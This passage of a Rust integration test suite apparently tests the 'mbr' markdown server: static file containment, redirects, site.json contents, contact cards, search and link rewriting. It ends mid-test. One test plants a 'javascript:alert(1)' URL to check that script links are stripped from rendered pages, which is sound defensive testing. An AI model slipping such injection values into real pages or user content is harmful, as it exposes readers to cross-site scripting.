async fn test_two_deep_static_folder_serves_assets() {
    let project = tempfile::tempdir().unwrap();
    let routes = project.path().join("src/routes");
    std::fs::create_dir_all(routes.join(".mbr")).unwrap();
    std::fs::write(routes.join("readme.md"), "# SvelteKit layout").unwrap();

    let images = project.path().join("static/images");
    std::fs::create_dir_all(&images).unwrap();
    std::fs::write(images.join("logo.png"), b"PNG bytes").unwrap();
    std::fs::write(project.path().join("static/favicon.ico"), b"ICO bytes").unwrap();
    // One level below the anchor, and one inside the markdown root's parent:
    // neither is under a served root, and reaching two levels up must not have
    // made either of them servable.
    std::fs::write(project.path().join("svelte.config.js"), b"secret").unwrap();
    std::fs::write(project.path().join("src/app.html"), b"secret").unwrap();

    let server = TestServer::start_at_path_with(routes, |config| {
        config.static_folder = "../../static".to_string();
    })
    .await;

    let response = server.get("/images/logo.png").await;
    assert_eq!(
        response.status(),
        200,
        "an asset two levels up must be served"
    );
    assert_eq!(response.bytes().await.unwrap().as_ref(), b"PNG bytes");

    let response = server.get("/favicon.ico").await;
    assert_eq!(response.status(), 200);
    assert_eq!(response.bytes().await.unwrap().as_ref(), b"ICO bytes");

    assert_eq!(server.get("/").await.status(), 200);

    // Containment holds at the new depth. Plain names rather than `..` paths
    // for the reason given in `test_peer_static_folder_serves_assets_and_ranges`:
    // reqwest normalizes `..` out before the request is sent.
    for path in ["/svelte.config.js", "/app.html"] {
        assert_eq!(
            server.get(path).await.status(),
            404,
            "{path} is outside both served roots and must not be served"
        );
    }
}

/// A trailing slash on a static file request used to depend on the platform's
/// `canonicalize()`: macOS tolerated it (200), Linux returned `ENOTDIR` (404).
/// Request paths are now normalized into a `VaultPath` before the filesystem
/// sees them, so the trailing separator means nothing on any platform and every
/// platform serves the file, as macOS did. (Name kept for history.)
#[tokio::test]
async fn test_static_folder_trailing_slash_platform_behavior() {
    let repo = TestRepo::new();
    repo.create_dir("static/images");
    repo.create_static_file("static/images/photo.png", b"image");

    let server = TestServer::start(&repo).await;
    let response = server.get("/images/photo.png/").await;

    assert_eq!(
        response.status(),
        200,
        "a trailing slash on a static file path serves the file on every platform"
    );
    let bytes = response.bytes().await.unwrap();
    assert_eq!(bytes.as_ref(), b"image");
}

#[tokio::test]
async fn test_404_for_missing_file() {
    let repo = TestRepo::new();

    let server = TestServer::start(&repo).await;
    let response = server.get("/nonexistent/").await;

    assert_eq!(response.status(), 404);
}

#[tokio::test]
async fn test_non_canonical_index_url_redirects() {
    let repo = TestRepo::new();
    repo.create_dir("docs");
    repo.create_markdown("docs/index.md", "# Docs");

    let server = TestServer::start(&repo).await;

    // Use a client that doesn't follow redirects
    let client = mbr::http_client_builder()
        .redirect(reqwest::redirect::Policy::none())
        .build()
        .unwrap();

    // Request /docs/index/ should get 301 redirect to /docs/
    let response = client.get(server.url("/docs/index/")).send().await.unwrap();

    assert_eq!(response.status(), 301);
    assert_eq!(response.headers().get("location").unwrap(), "/docs/");
}

#[tokio::test]
async fn test_root_index_url_redirects() {
    let repo = TestRepo::new();
    repo.create_markdown("index.md", "# Home");

    let server = TestServer::start(&repo).await;

    // Use a client that doesn't follow redirects
    let client = mbr::http_client_builder()
        .redirect(reqwest::redirect::Policy::none())
        .build()
        .unwrap();

    // Request /index/ should get 301 redirect to /
    let response = client.get(server.url("/index/")).send().await.unwrap();

    assert_eq!(response.status(), 301);
    assert_eq!(response.headers().get("location").unwrap(), "/");
}

#[tokio::test]
async fn test_markdown_with_frontmatter() {
    let repo = TestRepo::new();
    let mut frontmatter = HashMap::new();
    frontmatter.insert("title", "My Custom Title");

    repo.create_markdown_with_frontmatter("page.md", &frontmatter, "Page content here.");

    let server = TestServer::start(&repo).await;
    let html = server.get_text("/page/").await;

    // The title from frontmatter should be used in the page
    assert_html_contains(&html, "My Custom Title");
    assert_html_contains(&html, "Page content here.");
}

#[tokio::test]
async fn test_site_json_endpoint() {
    let repo = TestRepo::new();
    repo.create_markdown("test.md", "# Test");

    let server = TestServer::start(&repo).await;
    let response = server.get("/.mbr/site.json").await;

    assert_eq!(response.status(), 200);
    let content_type = response.headers().get("content-type").unwrap();
    assert!(content_type.to_str().unwrap().contains("application/json"));
}

/// A person's frontmatter, written the way the contacts docs show it.
const CONTACT_NOTE: &str = concat!(
    "---\n",
    "type: person\n",
    "title: Jane Doe\n",
    "company: Acme\n",
    "born: 1927-03-19\n",
    "aliases:\n",
    "  - Mare\n",
    "  - maiden_name: Mary Smith\n",
    "emails:\n",
    "  work: jane@abc.example\n",
    "phones:\n",
    "  - mobile: \"+1 303 555 0100\"\n",
    "urls:\n",
    "  homepage: https://jane.example\n",
    "social:\n",
    "  linkedin: https://linkedin.example/in/jdoe\n",
    "im:\n",
    "  signal: \"+1 303 555 0100\"\n",
    "addresses:\n",
    "  home:\n",
    "    city: Paris\n",
    "---\n",
    "Notes about Jane.\n",
);

/// A date label is matched case-insensitively everywhere, so `site.json` must
/// publish it under the lowercase key the charts read: an authored `Birthday`
/// both beats the legacy `born` and *is* the chart's birth year.
#[tokio::test]
async fn test_site_json_date_keys_are_lowercase() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "people/ada.md",
        "---\ntype: person\nborn: 1950\ndates:\n  Birthday: 1960-01-02\n  Wedding Day: 1985-06-01\n---\n",
    );
    repo.create_markdown(
        "people/bea.md",
        "---\ntype: person\ndates:\n  - DEATH: 2001\n---\n",
    );
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;
    let site: serde_json::Value =
        serde_json::from_str(&server.get_text("/.mbr/site.json").await).unwrap();
    let fm = |url: &str| {
        site["markdown_files"]
            .as_array()
            .unwrap()
            .iter()
            .find(|f| f["url_path"] == url)
            .unwrap_or_else(|| panic!("{url} in site.json"))["frontmatter"]
            .clone()
    };
    let ada = fm("/people/ada/");
    assert_eq!(ada["dates.birthday"], "1960-01-02", "{ada}");
    assert_eq!(ada["dates.wedding day"], "1985-06-01", "{ada}");
    let bea = fm("/people/bea/");
    assert_eq!(bea["dates.death"], "2001", "{bea}");
    for person in [&ada, &bea] {
        let dates: Vec<&String> = person
            .as_object()
            .unwrap()
            .keys()
            .filter(|k| k.starts_with("dates."))
            .collect();
        assert!(
            dates.iter().all(|k| **k == k.to_lowercase()),
            "one canonical lowercase key per date: {dates:?}"
        );
    }

    // The card agrees: one birthday, the authored one.
    let html = server.get_text("/people/ada/").await;
    assert!(html.contains("1960"), "{html}");
}

/// Contact details stay on the page and out of `site.json` (contract 0.2);
/// dates and aliases are normalized for the charts.
#[tokio::test]
async fn test_site_json_omits_contact_details() {
    let repo = TestRepo::new();
    repo.create_markdown("people/jane.md", CONTACT_NOTE);

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;
    let body = server.get_text("/.mbr/site.json").await;
    let site: serde_json::Value = serde_json::from_str(&body).unwrap();
    let jane = site["markdown_files"]
        .as_array()
        .unwrap()
        .iter()
        .find(|f| f["url_path"] == "/people/jane/")
        .expect("jane in site.json");
    let fm = jane["frontmatter"].as_object().unwrap();

    for key in fm.keys() {
        let root = key.split('.').next().unwrap();
        assert!(
            !["emails", "phones", "urls", "social", "im", "addresses"].contains(&root),
            "{key} leaked into site.json"
        );
    }
    for secret in ["jane@abc.example", "555 0100", "jane.example", "Paris"] {
        assert!(!body.contains(secret), "{secret} leaked into site.json");
    }
    assert_eq!(fm["dates.birthday"], "1927-03-19");
    assert_eq!(fm["aliases"], serde_json::json!(["Mare", "Mary Smith"]));
    assert_eq!(fm["company"], "Acme");

    // The page itself still carries them.
    let html = server.get_text("/people/jane/").await;
    assert!(html.contains("jane@abc.example"), "email missing from page");
}

/// The contact card renders server-side with safe links, links a wikilinked
/// company through the implied `employer` edge, and — once the inbound index
/// is built — states the backlink count without any client work.
#[tokio::test]
async fn test_contact_card_on_person_page() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "people/jane.md",
        concat!(
            "---\n",
            "type: person\n",
            "title: Jane Doe\n",
            "company: \"[[Acme Corp]]\"\n",
            "job_title: VP Marketing\n",
            "phones:\n  - mobile: \"+1 (303) 555-0100 ext. 12\"\n",
            "emails:\n  work: jane@abc.example\n",
            "urls:\n  bad: \"javascript:alert(1)\"\n",
            "---\n",
            "Notes about Jane.\n",
        ),
    );
    repo.create_markdown(
        "orgs/acme.md",
        "---\ntype: organization\ntitle: Acme Corp\n---\nA company.\n",
    );
    repo.create_markdown("notes/a.md", "Met [Jane](../people/jane.md).\n");
    repo.create_markdown("notes/b.md", "Again [[Jane Doe]].\n");

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    // The inbound index is built in the background after the scan; until then
    // the card carries the lazy placeholder instead of a count.
    let mut html = String::new();
    for _ in 0..100 {
        html = server.get_text("/people/jane/").await;
        if html.contains("<mbr-contact-backlinks count=") {
            break;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    assert!(
        html.contains(r#"<mbr-contact-backlinks count="2">"#),
        "backlink chip: {html}"
    );
    assert!(html.contains("Linked from 2 notes"));
    assert!(html.contains(r#"<h1 class="mbr-contact-card-name">Jane Doe</h1>"#));
    assert_eq!(html.matches("<h1").count(), 1);
    assert!(html.contains(r#"href="tel:+13035550100;ext=12""#));
    assert!(html.contains(r#"href="mailto:jane@abc.example""#));
    assert!(!html.contains(r#"href="javascript"#));
    assert!(
        html.contains(r#"<a href="/orgs/acme/">Acme Corp</a>"#),
        "company should link to the organization note: {html}"
    );

    // The organization gets the card (and the relationships element) too.
    let org = server.get_text("/orgs/acme/").await;
    assert!(org.contains(r#"data-kind="organization""#));
    assert!(org.contains("<mbr-genealogy></mbr-genealogy>"));
}

/// The card lists the page's relationships from the index — declared, derived
/// from another note's declaration, and the implied `employer` — labelled from
/// the registry, linking each resolved neighbour to a page that serves.
#[tokio::test]
async fn test_contact_card_relationships_section() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "people/jane.md",
        concat!(
            "---\n",
            "type: person\n",
            "title: Jane Doe\n",
            "company: \"[[Acme Corp]]\"\n",
            "relationships:\n",
            "  - {type: parent, to: \"[[John Doe]]\"}\n",
            "  - {type: spouse, to: \"[[Nobody Known]]\", label: first marriage}\n",
            "---\n",
            "Notes.\n",
        ),
    );
    repo.create_markdown(
        "people/john.md",
        "---\ntype: person\ntitle: John Doe\n---\n",
    );
    repo.create_markdown(
        "people/george.md",
        "---\ntype: person\ntitle: George\nrelationships:\n  - {type: parent, to: \"[[Jane Doe]]\"}\n---\n",
    );
    repo.create_markdown(
        "people/ann.md",
        "---\ntype: person\ntitle: Ann\nrelationships:\n  - {type: parent, to: \"[[Jane Doe]]\"}\n---\n",
    );
    repo.create_markdown(
        "orgs/acme.md",
        "---\ntype: organization\ntitle: Acme Corp\n---\n",
    );

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;
    let html = server.get_text("/people/jane/").await;

    assert!(
        html.contains(r#"aria-label="Relationships"><p class="mbr-contact-card-section-title">Relationships</p>"#),
        "{html}"
    );
    // Derived from George's and Ann's declarations, grouped under one label.
    assert!(
        html.contains(concat!(
            r#"<li data-predicate="child"><span class="mbr-contact-card-label">Children</span>"#,
            r#"<span class="mbr-contact-card-relation"><a href="/people/ann/">Ann</a></span>"#,
            r#"<span class="mbr-contact-card-relation"><a href="/people/george/">George</a></span></li>"#,
        )),
        "{html}"
    );
    assert!(html.contains(concat!(
        r#"<span class="mbr-contact-card-label">Parent</span>"#,
        r#"<span class="mbr-contact-card-relation"><a href="/people/john/">John Doe</a></span>"#,
    )));
    assert!(html.contains(concat!(
        r#"<span class="mbr-contact-card-label">Employer</span>"#,
        r#"<span class="mbr-contact-card-relation"><a href="/orgs/acme/">Acme Corp</a></span>"#,
    )));
    // An unresolved neighbour is plain text, with the edge's label beside it.
    assert!(
        html.contains(concat!(
            r#"<span class="mbr-contact-card-relation"><span>Nobody Known</span> "#,
            r#"<span class="mbr-contact-card-relation-note">first marriage</span></span>"#,
        )),
        "{html}"
    );

    // The link works.
    let george = server.get("/people/george/").await;
    assert_eq!(george.status(), 200);
    // George's own card names Jane through the declared edge.
    let george = server.get_text("/people/george/").await;
    assert!(george.contains(r#"<a href="/people/jane/">Jane Doe</a>"#));
}

/// `--no-relationship-tracking` leaves the card without a Relationships section.
#[tokio::test]
async fn test_contact_card_relationships_respect_tracking_switch() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "people/jane.md",
        "---\ntype: person\ntitle: Jane\nrelationships:\n  - {type: parent, to: \"[[John]]\"}\n---\n",
    );
    repo.create_markdown("people/john.md", "---\ntype: person\ntitle: John\n---\n");
    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.relationship_tracking = false;
    })
    .await;
    server.wait_for_scan().await;
    let html = server.get_text("/people/jane/").await;
    assert!(html.contains("mbr-contact-card"));
    assert!(!html.contains("mbr-contact-card-relationships"), "{html}");
}

/// The `site.json` contract the relationship charts read (contacts spec 0.2 /
/// 0.3), checked against the server's real output rather than the frontend's
/// fixtures. The charts never re-resolve wikilinks or guess orientation by
/// name, so each of these is load-bearing:
///
/// - every built-in type carries `category`, and `hierarchy` exactly when it
///   is hierarchical (absent, not `null`, on symmetric types) — the org chart
///   draws `work` + hierarchy edges, the family chart only `family` ones;
/// - a `company: "[[X]]"` wikilink *alone* — no `relationships:` entry — puts a
///   derived `employer` edge on the person and `employee` on the organization,
///   which is the only thing that places that person in the org chart on both
///   pages;
/// - legacy `born`/`died` arrive as `dates.birthday`/`dates.death` strings, and
///   labeled aliases as plain names.
#[tokio::test]
async fn test_site_json_contract_for_relationship_charts() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "orgs/acme.md",
        "---\ntype: organization\ntitle: Acme Corp\n---\nA company.\n",
    );
    repo.create_markdown(
        "people/bob.md",
        "---\ntype: person\ntitle: Bob Stone\n---\nManager.\n",
    );
    repo.create_markdown(
        "people/zoe.md",
        concat!(
            "---\n",
            "type: person\n",
            "title: Zoe Park\n",
            "company: \"[[Acme Corp]]\"\n",
            "relationships:\n",
            "  - type: reports_to\n",
            "    to: \"[[Bob Stone]]\"\n",
            "---\n",
            "Employed only through the company field.\n",
        ),
    );
    repo.create_markdown(
        "people/olga.md",
        concat!(
            "---\n",
            "type: person\n",
            "title: Olga Stone\n",
            "born: \"1912-05-04\"\n",
            "died: \"1990\"\n",
            "aliases:\n",
            "  - Ollie\n",
            "  - maiden_name: Olga Brandt\n",
            "---\n",
            "Legacy genealogy fields.\n",
        ),
    );

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;
    let site = get_json(&server, "/.mbr/site.json").await;

    // (name, hierarchy, category) for all eleven built-in types.
    let expected = [
        ("parent", Some("up"), "family"),
        ("child", Some("down"), "family"),
        ("spouse", None, "family"),
        ("sibling", None, "family"),
        ("reports_to", Some("up"), "work"),
        ("manages", Some("down"), "work"),
        ("assistant", Some("down"), "work"),
        ("assists", Some("up"), "work"),
        ("employer", Some("up"), "work"),
        ("employee", Some("down"), "work"),
        ("colleague", None, "work"),
    ];
    let types = site["relationship_types"]
        .as_array()
        .expect("relationship_types array");
    assert_eq!(
        types.len(),
        expected.len(),
        "built-in type count: {types:?}"
    );
    for (name, hierarchy, category) in expected {
        let t = types
            .iter()
            .find(|t| t["name"] == name)
            .unwrap_or_else(|| panic!("{name} missing from relationship_types"));
        assert_eq!(t["category"], category, "{name} category");
        match hierarchy {
            Some(h) => assert_eq!(t["hierarchy"], h, "{name} hierarchy"),
            None => assert!(
                t.get("hierarchy").is_none(),
                "{name} must omit hierarchy, got {t}"
            ),
        }
    }

    let files = site["markdown_files"].as_array().expect("markdown_files");
    let note = |url: &str| {
        files
            .iter()
            .find(|f| f["url_path"] == url)
            .unwrap_or_else(|| panic!("{url} missing from site.json"))
    };
    let has_edge = |url: &str, predicate: &str, neighbor: &str, derived: bool| {
        note(url)["relationships"].as_array().is_some_and(|rels| {
            rels.iter().any(|r| {
                r["predicate"] == predicate
                    && r["neighbor"] == neighbor
                    && r["resolved"] == true
                    && r["derived"] == derived
            })
        })
    };

    assert!(
        has_edge("/people/zoe/", "employer", "/orgs/acme/", true),
        "company wikilink should imply a derived employer edge: {}",
        note("/people/zoe/")
    );
    assert!(
        has_edge("/orgs/acme/", "employee", "/people/zoe/", true),
        "organization should list the company-derived employee: {}",
        note("/orgs/acme/")
    );
    assert!(has_edge(
        "/people/zoe/",
        "reports_to",
        "/people/bob/",
        false
    ));
    assert!(has_edge("/people/bob/", "manages", "/people/zoe/", true));

    let olga = &note("/people/olga/")["frontmatter"];
    assert_eq!(olga["dates.birthday"], "1912-05-04");
    assert_eq!(olga["dates.death"], "1990");
    assert_eq!(olga["aliases"], serde_json::json!(["Ollie", "Olga Brandt"]));
}

/// Serving a hidden directory by name (`mbr -s .scratch`) must index it.
///
/// Root discovery deliberately walks *upward* to the enclosing repository, so
/// the root here is the temp repo and `.scratch` is just another hidden
/// directory as far as the scanner's leading-dot rule is concerned. It used to
/// be skipped, which produced the worst possible symptom: `/.scratch/alpha/`
/// served 200 (path resolution hits the disk) while `site.json`, the directory
/// listing and search all reported the folder as empty.
#[tokio::test]
async fn test_site_json_includes_an_explicitly_named_hidden_dir() {
    let repo = TestRepo::new();
    repo.create_markdown(".scratch/alpha.md", "# Alpha");
    repo.create_markdown(".scratch/beta.md", "# Beta");
    // Nested inside the named directory, so still tooling state, still skipped.
    repo.create_markdown(".scratch/.obsidian/workspace.md", "# Tooling");
    // A hidden sibling nobody named.
    repo.create_markdown(".private/secret.md", "# Secret");

    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.explicit_hidden_dirs = vec![PathBuf::from(".scratch")];
    })
    .await;

    let body = server.get_text("/.mbr/site.json").await;
    let site: serde_json::Value = serde_json::from_str(&body).expect("site.json must be JSON");
    let urls: Vec<&str> = site["markdown_files"]
        .as_array()
        .expect("markdown_files array")
        .iter()
        .filter_map(|file| file["url_path"].as_str())
        .collect();

    assert!(
        urls.contains(&"/.scratch/alpha/") && urls.contains(&"/.scratch/beta/"),
        "the named hidden directory must be indexed, got {urls:?}"
    );
    assert!(
        !urls.iter().any(|url| url.contains("workspace")),
        "a dot directory nested inside the named one must stay ignored, got {urls:?}"
    );
    assert!(
        !urls.iter().any(|url| url.contains("secret")),
        "an unnamed sibling hidden directory must stay ignored, got {urls:?}"
    );

    // The listing was the other half of the symptom, and is served from the
    // same index, so it must agree.
    let listing = server.get_text("/.scratch/").await;
    assert_html_contains(&listing, "alpha");
}

#[tokio::test]
async fn test_default_css_served() {
    let repo = TestRepo::new();

    let server = TestServer::start(&repo).await;
    let response = server.get("/.mbr/theme.css").await;

    assert_eq!(response.status(), 200);
    let content_type = response.headers().get("content-type").unwrap();
    assert!(content_type.to_str().unwrap().contains("text/css"));
}

/// `<mbr-katex>` fetches the AsciiMath converter from `/.mbr/` only on a page
/// with an ```` ```asciimath ```` fence; it is a compiled-in default asset.
#[tokio::test]
async fn test_asciimath2tex_asset_served() {
    let repo = TestRepo::new();

    let server = TestServer::start(&repo).await;
    let response = server.get("/.mbr/asciimath2tex.min.js").await;

    assert_eq!(response.status(), 200);
    let content_type = response.headers().get("content-type").unwrap();
    assert!(
        content_type
            .to_str()
            .unwrap()
            .contains("application/javascript"),
        "{content_type:?}"
    );
    let body = response.text().await.unwrap();
    assert!(body.contains("AsciiMathParser"));
}

/// A server page renders math fences as display math for `<mbr-katex>`.
#[tokio::test]
async fn test_math_fences_render_as_display_math() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "math.md",
        "# Math\n\n```latex\na &= b \\\\\n- c &= d\n```\n\n```asciimath\nsum_(i=1)^n i\n```\n\n```tex\n\\documentclass{article}\n```\n",
    );

    let server = TestServer::start(&repo).await;
    let page = server.get_text("/math/").await;

    assert!(
        page.contains(">a &amp;= b \\\\\n- c &amp;= d\n</div>"),
        "latex fence body kept verbatim in a div: {page}"
    );
    assert!(
        page.contains("math math-display math-asciimath"),
        "asciimath fence: {page}"
    );
    assert!(
        page.contains("<code class=\"language-tex\">"),
        "tex stays code: {page}"
    );
}

/// A server page renders a data fence (```csv, …) as a table, keeping its
/// review line, and an empty one as the code block it was.
#[tokio::test]
async fn test_data_fences_render_as_tables() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "data.md",
        "# Data\n\n```csv\nitem,price\n\"pen, blue\",$1.50\n```\n\n```tsv header=false\na\tb\n```\n\n```csv\n```\n",
    );

    let server = TestServer::start(&repo).await;
    let page = server.get_text("/data/").await;

    assert!(
        page.contains(
            "<div class=\"mbr-table-scroll\"><table class=\"mbr-data-table\" data-mbr-line=\"3\">"
        ),
        "csv fence is a table with its line: {page}"
    );
    assert!(
        page.contains("<tr><td>pen, blue</td><td class=\"mbr-num\">$1.50</td></tr>"),
        "quoted cell and numeric column: {page}"
    );
    assert!(
        page.contains("<tbody>\n<tr><td>a</td><td>b</td></tr>"),
        "header=false tsv: {page}"
    );
    assert!(
        page.contains("<code class=\"language-csv\"></code></pre>"),
        "an empty fence stays code: {page}"
    );
}

/// The print stylesheet hides chrome with an allowlist -- it hides *every*
/// child of `<body>` that is not `<main>` (see the "Print Styles" section of
/// `templates/theme.css`). That is only safe while the page templates actually
/// put the rendered content in a `<main>` element, and nothing in the compiler
/// or the template engine enforces that coupling: renaming the container to a
/// `<div>` would still serve a perfectly good page that prints as a blank
/// sheet. Pin both halves together here so the drift fails loudly.
#[tokio::test]
async fn test_print_allowlist_matches_content_container() {
    let repo = TestRepo::new();
    repo.create_markdown("test.md", "# Printable\n\nBody text.");

    let server = TestServer::start(&repo).await;

    let css = server.get_text("/.mbr/theme.css").await;
    assert!(
        css.contains("body > *:not(main, mbr-genealogy, .mbr-print-keep)"),
        "print styles should hide body children via an allowlist"
    );

    let page = server.get_text("/test/").await;
    assert!(
        page.contains("<main id=\"wrapper\""),
        "rendered content must live in <main>, or the print allowlist hides it"
    );
    assert!(
        page.contains("Body text."),
        "sanity: the page should contain the rendered markdown"
    );
}

// ============================================================================
// Search endpoint tests
// ============================================================================

#[tokio::test]
async fn test_search_endpoint_returns_json() {
    let repo = TestRepo::new();
    repo.create_markdown("test.md", "# Test Page\n\nSome searchable content.");

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;
    let response = server.post_json("/.mbr/search", r#"{"q": "test"}"#).await;

    assert_eq!(response.status(), 200);
    let content_type = response.headers().get("content-type").unwrap();
    assert!(content_type.to_str().unwrap().contains("application/json"));
}

#[tokio::test]
async fn test_search_finds_by_title() {
    let repo = TestRepo::new();
    let mut frontmatter = HashMap::new();
    frontmatter.insert("title", "Unique Search Title");
    repo.create_markdown_with_frontmatter("findme.md", &frontmatter, "Some content.");

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;
    let response = server
        .post_json("/.mbr/search", r#"{"q": "Unique Search"}"#)
        .await;

    assert_eq!(response.status(), 200);
    let body: serde_json::Value = response.json().await.unwrap();

    assert!(body["total_matches"].as_i64().unwrap() >= 1);
    let results = body["results"].as_array().unwrap();
    assert!(!results.is_empty());

    // Check that our file was found
    let found = results
        .iter()
        .any(|r| r["url_path"].as_str().unwrap().contains("findme"));
    assert!(found, "Expected to find 'findme' in results: {:?}", results);
}

#[tokio::test]
async fn test_search_with_scope_metadata() {
    let repo = TestRepo::new();
    let mut frontmatter = HashMap::new();
    frontmatter.insert("title", "Metadata Only Title");
    repo.create_markdown_with_frontmatter("meta.md", &frontmatter, "Body text without match.");

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;
    let response = server
        .post_json(
            "/.mbr/search",
            r#"{"q": "Metadata Only", "scope": "metadata"}"#,
        )
        .await;

    assert_eq!(response.status(), 200);
    let body: serde_json::Value = response.json().await.unwrap();

    assert!(body["total_matches"].as_i64().unwrap() >= 1);
}

#[tokio::test]
async fn test_search_with_limit() {
    let repo = TestRepo::new();
    // Create multiple files
    for i in 1..=5 {
        repo.create_markdown(&format!("file{}.md", i), &format!("# File {} content", i));
    }

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;
    let response = server
        .post_json("/.mbr/search", r#"{"q": "file", "limit": 2}"#)
        .await;

    assert_eq!(response.status(), 200);
    let body: serde_json::Value = response.json().await.unwrap();

    let results = body["results"].as_array().unwrap();
    assert!(
        results.len() <= 2,
        "Expected at most 2 results, got {}",
        results.len()
    );
}

#[tokio::test]
async fn test_search_includes_duration() {
    let repo = TestRepo::new();
    repo.create_markdown("test.md", "# Test");

    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;
    let response = server.post_json("/.mbr/search", r#"{"q": "test"}"#).await;

    assert_eq!(response.status(), 200);
    let body: serde_json::Value = response.json().await.unwrap();

    assert!(
        body["duration_ms"].is_number(),
        "Expected duration_ms in response"
    );
    assert!(
        body["query"].as_str().unwrap() == "test",
        "Expected query echo in response"
    );
}

// ==================== Link Transformation Tests ====================

#[tokio::test]
async fn test_link_transform_regular_markdown() {
    // Regular markdown file (not index) - relative links get ../ prefix
    let repo = TestRepo::new();
    repo.create_dir("docs");
    repo.create_markdown("docs/guide.md", "# Guide\n\n[Other Doc](other.md)");

    let server = TestServer::start(&repo).await;
    let html = server.get_text("/docs/guide/").await;

    // guide.md becomes /docs/guide/, so link to other.md should be ../other/
    assert!(
        html.contains(r#"href="../other/""#),
        "Regular markdown should transform other.md to ../other/. Got: {}",
        html
    );
}

#[tokio::test]
async fn test_link_transform_index_file() {
    // Index file - relative links do NOT get ../ prefix
    let repo = TestRepo::new();
    repo.create_dir("docs");
    repo.create_markdown("docs/index.md", "# Docs Index\n\n[Guide](guide.md)");

    let server = TestServer::start(&repo).await;
    let html = server.get_text("/docs/").await;

    // index.md becomes /docs/, so link to guide.md should be guide/
    assert!(
        html.contains(r#"href="guide/""#),
        "Index file should transform guide.md to guide/ (no ../). Got: {}",
        html
    );
}

#[tokio::test]
async fn test_link_transform_root_index() {
    // Root index.md - links to subdirectory files
    let repo = TestRepo::new();
    repo.create_markdown("index.md", "# Home\n\n[Docs Guide](docs/guide.md)");
    repo.create_dir("docs");
    repo.create_markdown("docs/guide.md", "# Guide");

    let server = TestServer::start(&repo).await;
    let html = server.get_text("/").await;

    // Root index.md - link should be docs/guide/
    assert!(
        html.contains(r#"href="docs/guide/""#),
        "Root index should transform docs/guide.md to docs/guide/. Got: {}",
        html
    );
}

#[tokio::test]
async fn test_link_transform_preserves_anchors() {
    let repo = TestRepo::new();
    repo.create_dir("docs");
    repo.create_markdown(
        "docs/page.md",
        "# Page\n\n[Other Section](other.md#section)",
    );

    let server = TestServer::start(&repo).await;
    let html = server.get_text("/docs/page/").await;

    assert!(
        html.contains(r#"href="../other/#section""#),
        "Anchors should be preserved. Got: {}",
        html
    );
}

#[tokio::test]
async fn test_link_transform_preserves_absolute_urls() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "page.md",
        "# Page\n\n[External](https://example.com)\n\n[Root](/about/)",
    );

    let server = TestServer::start(&repo).await;
    let html = server.get_text("/page/").await;

    assert!(
        html.contains(r#"href="https://example.com""#),
        "Absolute URLs should remain unchanged. Got: {}",
        html
    );
    assert!(
        html.contains(r#"href="/about/""#),
        "Root-relative URLs should remain unchanged. Got: {}",
        html
    );
}

#[tokio::test]
async fn test_link_transform_static_files() {
    // Static file links (images, etc.) should also be transformed
    let repo = TestRepo::new();
    repo.create_dir("docs");
    repo.create_markdown("docs/page.md", "# Page\n\n![Image](images/photo.jpg)");

    let server = TestServer::start(&repo).await;
    let html = server.get_text("/docs/page/").await;

    assert!(
        html.contains(r#"src="../images/photo.jpg""#),
        "Image paths should be transformed. Got: {}",
        html
    );
}

#[tokio::test]
async fn test_link_transform_index_collapse() {
    // Link to folder/index.md should collapse to folder/
    let repo = TestRepo::new();
    repo.create_dir("docs");
    repo.create_markdown("docs/page.md", "# Page\n\n[Subfolder](subfolder/index.md)");

    let server = TestServer::start(&repo).await;
    let html = server.get_text("/docs/page/").await;

    assert!(
        html.contains(r#"href="../subfolder/""#),
        "Links to index.md should collapse to folder/. Got: {}",
        html
    );
}

// ==================== Canonical URL Redirect Tests ====================

/// The safety net. A markdown page has exactly one URL — the directory-style
/// one — and serving it at any other spelling with a 200 silently rebases every
/// relative link the page emitted, so the damage lands on the *next* click.
/// This fixes every source of a slashless URL, not just hrefs mbr generated:
/// hand-typed URLs, inbound external links and stale bookmarks too.
#[tokio::test]
async fn test_slashless_markdown_url_redirects_to_canonical() {
    let repo = TestRepo::new();
    repo.create_markdown("docs/guide.md", "# Guide");
    repo.create_markdown("docs/index.md", "# Docs");
    repo.create_markdown("readme.md", "# Readme");

    let server = TestServer::start(&repo).await;

    for (requested, canonical) in [
        ("/docs/guide", "/docs/guide/"),
        ("/readme", "/readme/"),
        // A directory whose index.md is the page.
        ("/docs", "/docs/"),
        // The extension-bearing spelling is just another non-canonical URL.
        ("/docs/guide.md", "/docs/guide/"),
    ] {
        let response = server.get_no_redirect(requested).await;
        assert_eq!(
            response.status(),
            301,
            "{requested} must redirect, not serve in place"
        );
        assert_eq!(
            response
                .headers()
                .get("location")
                .and_then(|v| v.to_str().ok()),
            Some(canonical),
            "{requested} must redirect to its canonical URL"
        );
    }

    // The canonical URL itself must not redirect (no loops).
    assert_eq!(server.get_no_redirect("/docs/guide/").await.status(), 200);
    assert_eq!(server.get_no_redirect("/docs/").await.status(), 200);
    assert_eq!(server.get_no_redirect("/").await.status(), 200);
}

/// The query string is part of the request the client made; dropping it changes
/// what the target page renders. The fragment is deliberately *not* echoed —
/// it never leaves the browser, and RFC 9110 §10.2.2 makes the client reapply
/// the original one to a fragment-less `Location`.
#[tokio::test]
async fn test_canonical_redirect_preserves_query_string() {
    let repo = TestRepo::new();
    repo.create_markdown("docs/guide.md", "# Guide");

    let server = TestServer::start(&repo).await;
    let response = server.get_no_redirect("/docs/guide?a=1&b=two").await;

    assert_eq!(response.status(), 301);
    assert_eq!(
        response
